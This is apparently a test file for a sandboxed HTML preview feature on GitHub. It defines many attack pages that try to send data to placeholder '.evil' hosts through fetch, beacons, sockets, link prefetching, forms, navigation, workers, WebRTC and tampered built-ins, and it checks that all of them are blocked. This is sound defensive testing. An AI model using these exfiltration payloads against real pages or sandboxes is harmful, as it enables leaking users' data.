// A page tries every way we know to send data out. Any request or connection
// to a ".evil" name, and any WebRTC packet, is a failure.

import assert from 'node:assert/strict';
import { after, before, beforeEach, test } from 'node:test';
import { assertNothingLeft, start, until } from './harness.js';

const E = (name) => `https://${name}.evil/secret`;
const script = (code) => `<!doctype html><html><head></head><body><p>x</p><script>try { ${code} } catch (e) { window.error = String(e); }</script></body></html>`;
const LINKS = ['preconnect', 'dns-prefetch', 'prefetch', 'preload', 'modulepreload', 'prerender', 'manifest', 'icon', 'stylesheet'];
const links = (tag) => LINKS.map((rel) => `<${tag} rel="${rel}" as="script" href="${E(`${tag.replace(':', '-')}-${rel}`.toLowerCase())}">`).join('');

const ATTACKS = {
  'static hints': `<!doctype html><head>${links('link')}<meta http-equiv="refresh" content="0;url=${E('meta')}"><base href="${E('base')}"></head><a ping="${E('ping')}" href="#x">x</a><img src="${E('img')}"><img src="relative.png"><iframe src="${E('iframe')}"></iframe><video src="${E('video')}" poster="${E('poster')}"></video><object data="${E('object')}"></object><embed src="${E('embed')}"><svg><image href="${E('svg')}"/><use href="${E('use')}#a"/><script href="${E('svgscript')}"></script></svg><style>@import url(${E('import')});p{background:url(${E('css')})}</style><p style="background:url(${E('inline')})">x</p><template><link rel="preconnect" href="${E('template')}"></template><script>document.body.append(document.querySelector('template').content)</script>`,
  'fetch, XHR and beacon': script(`fetch('${E('fetch')}').catch(() => {}); navigator.sendBeacon('${E('beacon')}', 'x'); const x = new XMLHttpRequest(); x.open('POST', '${E('xhr')}'); x.send('x');`),
  'sockets and streams': script(`try { new WebSocket('wss://ws.evil/secret') } catch {} try { new EventSource('${E('sse')}') } catch {} try { new WebTransport('${E('wt')}') } catch {}`),
  'elements': script(`for (const [tag, name] of [['img','src'],['script','src'],['video','src'],['audio','src'],['iframe','src'],['embed','src'],['object','data'],['source','src'],['track','src'],['input','src'],['frame','src']]) { const e = document.createElement(tag); if (tag === 'input') e.type = 'image'; e[name] = 'https://' + tag + '-dyn.evil/secret'; document.body.append(e); const f = document.createElement(tag); f.setAttribute(name, 'https://' + tag + '-attr.evil/secret'); document.body.append(f); }`),
  'link elements': script(`for (const rel of ${JSON.stringify(LINKS)}) { const l = document.createElement('link'); l.rel = rel; l.as = 'script'; l.href = 'https://' + rel + '-prop.evil/secret'; document.head.append(l); const m = document.createElementNS('http://www.w3.org/1999/xhtml', 'h:LINK'.toLowerCase()); m.setAttribute('rel', rel); m.setAttribute('href', 'https://' + rel + '-ns.evil/secret'); document.head.append(m); }`),
  'link markup': script(`const L = (n) => '<LiNk rel="preconnect" href="https://' + n + '.evil/"><link/rel="prerender" href="https://' + n + '-pre.evil/">'; const d = () => { const e = document.createElement('div'); document.body.append(e); return e; };
    d().innerHTML = L('inner'); d().outerHTML = L('outer'); d().insertAdjacentHTML('beforeend', L('adjacent')); document.write(L('write')); document.body.append(document.createRange().createContextualFragment(L('range')));
    document.body.append(document.importNode(new DOMParser().parseFromString(L('parser'), 'text/html').head, true)); d().setHTMLUnsafe(L('unsafe')); const tpl = document.createElement('template'); tpl.innerHTML = L('tpl'); document.body.append(tpl.content);
    const root = d().attachShadow({ mode: 'open' }); root.innerHTML = L('shadow'); document.body.append(Document.parseHTMLUnsafe(L('static')).documentElement);`),
  'sanitizer markup': script(`const o = { sanitizer: { elements: [{ name: 'link', attributes: ['rel', 'href'] }] } }; document.body.setHTML('<link rel="prerender" href="${E('sanitizer')}">', o); `),
  'XML markup': script(`const X = (s) => document.body.append(document.adoptNode(new DOMParser().parseFromString(s, 'application/xhtml+xml').documentElement));
    X('<h:link xmlns:h="http://www.w3.org/1999/xhtml" rel="prerender" href="${E('xmlprefix')}"/>'); try { X('<!DOCTYPE d [<!ENTITY e "&#60;link rel=\\'prerender\\' href=\\'${E('entity')}\\'/>">]><div xmlns="http://www.w3.org/1999/xhtml">&e;</div>') } catch {}`),
  'changed built-in functions': script(`String.prototype.replace = function () { return String(this) }; String.prototype.slice = function () { return String(this) }; String.prototype.indexOf = () => -1; String.prototype.toLowerCase = () => 'div'; Array.prototype.indexOf = () => -1; RegExp.prototype.exec = () => null; Reflect.apply = () => null; document.body.innerHTML = '<link rel="prerender" href="${E('tampered')}"><iframe srcdoc="<script>new RTCPeerConnection()</' + 'script>"></iframe>'; const l = document.createElement('LINK'); l.setAttribute('rel', 'prerender'); l.setAttribute('href', '${E('tampered2')}'); document.body.append(l);`),
  'jump by script': script(`location.href = '${E('jump')}'`),
  'jump by hidden script': script(`eval("location.href = '${E('evaljump')}'"); setTimeout("location.assign('${E('timerjump')}')", 200); const { location: hidden } = window; hidden.replace('${E('aliasjump')}');`),
  'jump by click': script(`const a = document.createElement('a'); a.href = '${E('click')}'; a.ping = '${E('clickping')}'; document.body.append(a); a.click();`),
  'jump by stopped click': script(`const a = document.createElement('a'); a.href = '${E('stopped')}'; a.onclick = (e) => e.stopPropagation(); document.body.append(a); a.click();`),
  'jump by form': script(`const f = document.createElement('form'); f.action = '${E('form')}'; f.method = 'post'; document.body.append(f); f.submit();`),
  'jump by refresh': script(`const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=${E('refresh')}'; document.head.append(m);`),
  'windows': script(`window.open('${E('open')}'); try { top.location = '${E('top')}' } catch {} try { parent.location = '${E('parent')}' } catch {} const a = document.createElement('a'); a.href = '${E('blank')}'; a.target = '_blank'; a.download = 'x'; document.body.append(a); a.click();`),
  'style by script': script(`const s = document.createElement('style'); s.textContent = '@import url(${E('import2')}); @font-face { font-family: q; src: url(${E('font')}) } p { font-family: q; background: url(${E('bg')}) }'; document.head.append(s); new FontFace('z', 'url(${E('fontface')})').load().catch(() => {});`),
  'workers': script(`const w = new Worker(URL.createObjectURL(new Blob(["fetch('${E('worker')}').catch(() => {}); try { importScripts('${E('importscripts')}') } catch {} new WebSocket('wss://workerws.evil/')"])));`),
  'speculation rules': script(`const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prefetch: [{ urls: ['${E('spec')}'], eagerness: 'immediate' }], prerender: [{ urls: ['${E('spec2')}'], eagerness: 'immediate' }] }); document.head.append(s);`),
  'module imports': script(`import('${E('import3')}').catch(() => {}); const n = 'computed'; import('https://' + [n].join() + '.evil/x.js').catch(() => {});`),
  'WebRTC': script(`const W = (w) => { const c = new w.RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:UDP' }] }); c.createDataChannel('x'); c.createOffer().then((o) => c.setLocalDescription(o)); }; try { W(window) } catch {}
    const f = document.createElement('iframe'); f.srcdoc = '<script>(' + W + ')(window)</' + 'script>'; document.body.append(f); document.body.insertAdjacentHTML('beforeend', '<iframe srcdoc="&lt;script&gt;(' + String(W).replace(/"/g, '&quot;') + ')(window)&lt;/script&gt;"></iframe>'); const j = document.createElement('iframe'); j.src = 'javascript:(' + W + ')(window)'; document.body.append(j); const b = document.createElement('iframe'); document.body.append(b); try { W(b.contentWindow) } catch {} document.write('<iframe srcdoc="&lt;script&gt;(' + String(W).replace(/"/g, '&quot;') + ')(window)&lt;/script&gt;"></iframe>');`),
  'addresses made for the viewer': script(`const send = (op, url, base) => parent.postMessage({ htmlPreview: { op, url, base: base ?? '${E('msgbase')}' } }, '*', [new MessageChannel().port1]); for (const op of ['read', 'script', 'style', 'frame', 'module', 'open', 'blocked', 'jump', 'constructor', '__proto__', 'ready', 'left']) { send(op, '${E('message')}'); send(op, 'x.js'); send(op, 'https://github.com/o/other/raw/main/x'); send(op, 'https://repo.invalid/..%2f..%2f..%2fx'); }`),
  'sites allowed for libraries': script(`const s = document.createElement('script'); s.src = 'https://cdn.example/' + ['lib', 'js'].join('.') + '?secret'; document.body.append(s);`),
};
// Outside names are static text here, so this checks the rule for the build as well.
const files = Object.fromEntries(Object.values(ATTACKS).map((html, i) => [`${i}.html`, html]));

let t;
before(async () => {
  t = await start({ repos: { 'o/r': { files } }, sites: { 'cdn.example/lib.js?secret': { body: '' } } });
  for (const name in files) files[name] = files[name].replaceAll(':UDP', `:${t.udpPort}`);
});
after(() => t?.stop());
beforeEach(() => t.settings({}));

/**
 * Files with a fixed address on another site may be downloaded before the page
 * runs; that is the design. So these pages use the site list to rule it out,
 * and whatever still arrives was sent by the running page.
 */
for (const [index, name] of Object.keys(ATTACKS).entries()) {
  test(`no way out: ${name}`, async () => {
    await t.settings({ sites: ['cdn.example'] });
    await t.preview('o/r', `${index}.html`);
    await t.page.waitForTimeout(700);
    assertNothingLeft(t);
    assert.equal(t.page.url().startsWith('https://github.com/o/r/blob/'), true);
    assert.equal(t.context.pages().filter((p) => p.url().includes('evil')).length, 0);
    assert.ok(t.requests.filter((r) => r.host === 'github.com').every((r) => r.path.startsWith('/o/r/')));
  });
}

test('with all sites allowed, downloads happen before the page runs', async () => {
  files['order.html'] = `<!doctype html><script src="https://cdn.example/lib.js?secret"></script><script>window.started = Date.now(); setTimeout(() => { const s = document.createElement('script'); s.src = 'https://cdn.example/lib.js?' + document.title + 'late'; document.body.append(s); }, 50);</script>`;
  const frame = await t.preview('o/r', 'order.html');
  await t.page.waitForTimeout(400);
  const started = await frame.evaluate(() => window.started);
  assert.equal(t.outside().length, 1);
  assert.ok(t.outside()[0].time <= started);
});

test('with scripts off, nothing of the page runs but links still work', async () => {
  files['off.html'] = '<!doctype html><script>document.title = "BAD"</script><script src="x.js"></script><p onclick="document.title=\'BAD\'">p</p><noscript><b>shown</b></noscript><a href="javascript:document.title=\'BAD\'" id="j">j</a><a href="target.html" id="a">a</a>';
  files['x.js'] = 'document.title = "BAD"';
  files['target.html'] = '<!doctype html><h1>Target</h1>';
  await t.settings({ scripts: false });
  const frame = await t.preview('o/r', 'off.html');
  await frame.click('p');
  await frame.click('#j');
  assert.equal(await frame.evaluate(() => document.title), '');
  assert.equal(await frame.evaluate(() => document.querySelector('b').innerText), 'shown');
  assert.ok(!t.requests.some((r) => r.path.endsWith('/x.js')));
  await frame.click('#a');
  await until(async () => (await t.path()) === 'target.html', 'link');
});

test('Chrome preloading is off only while a preview is open', async () => {
  const get = () => t.worker.evaluate(async () => (await chrome.privacy.network.networkPredictionEnabled.get({})).value);
  files['plain.html'] = '<!doctype html><p>x</p>';
  await t.preview('o/r', 'plain.html');
  assert.equal(await get(), false);
  await t.viewer().click('#close');
  await until(async () => (await get()) === true, 'setting restored');
  assert.equal(await t.page.locator('.html-preview-overlay').count(), 0);
});

test('the page cannot reach extension APIs or the GitHub page', async () => {
  files['reach.html'] = script(`window.result = [typeof chrome === 'undefined' || typeof chrome.runtime?.sendMessage, origin]; try { window.gh = top.document.title } catch (e) { window.gh = e.name }`);
  const frame = await t.preview('o/r', 'reach.html');
  assert.deepEqual(await frame.evaluate(() => [window.result[0] === true || window.result[0] === 'undefined', window.result[1], window.gh]), [true, 'null', 'SecurityError']);
});
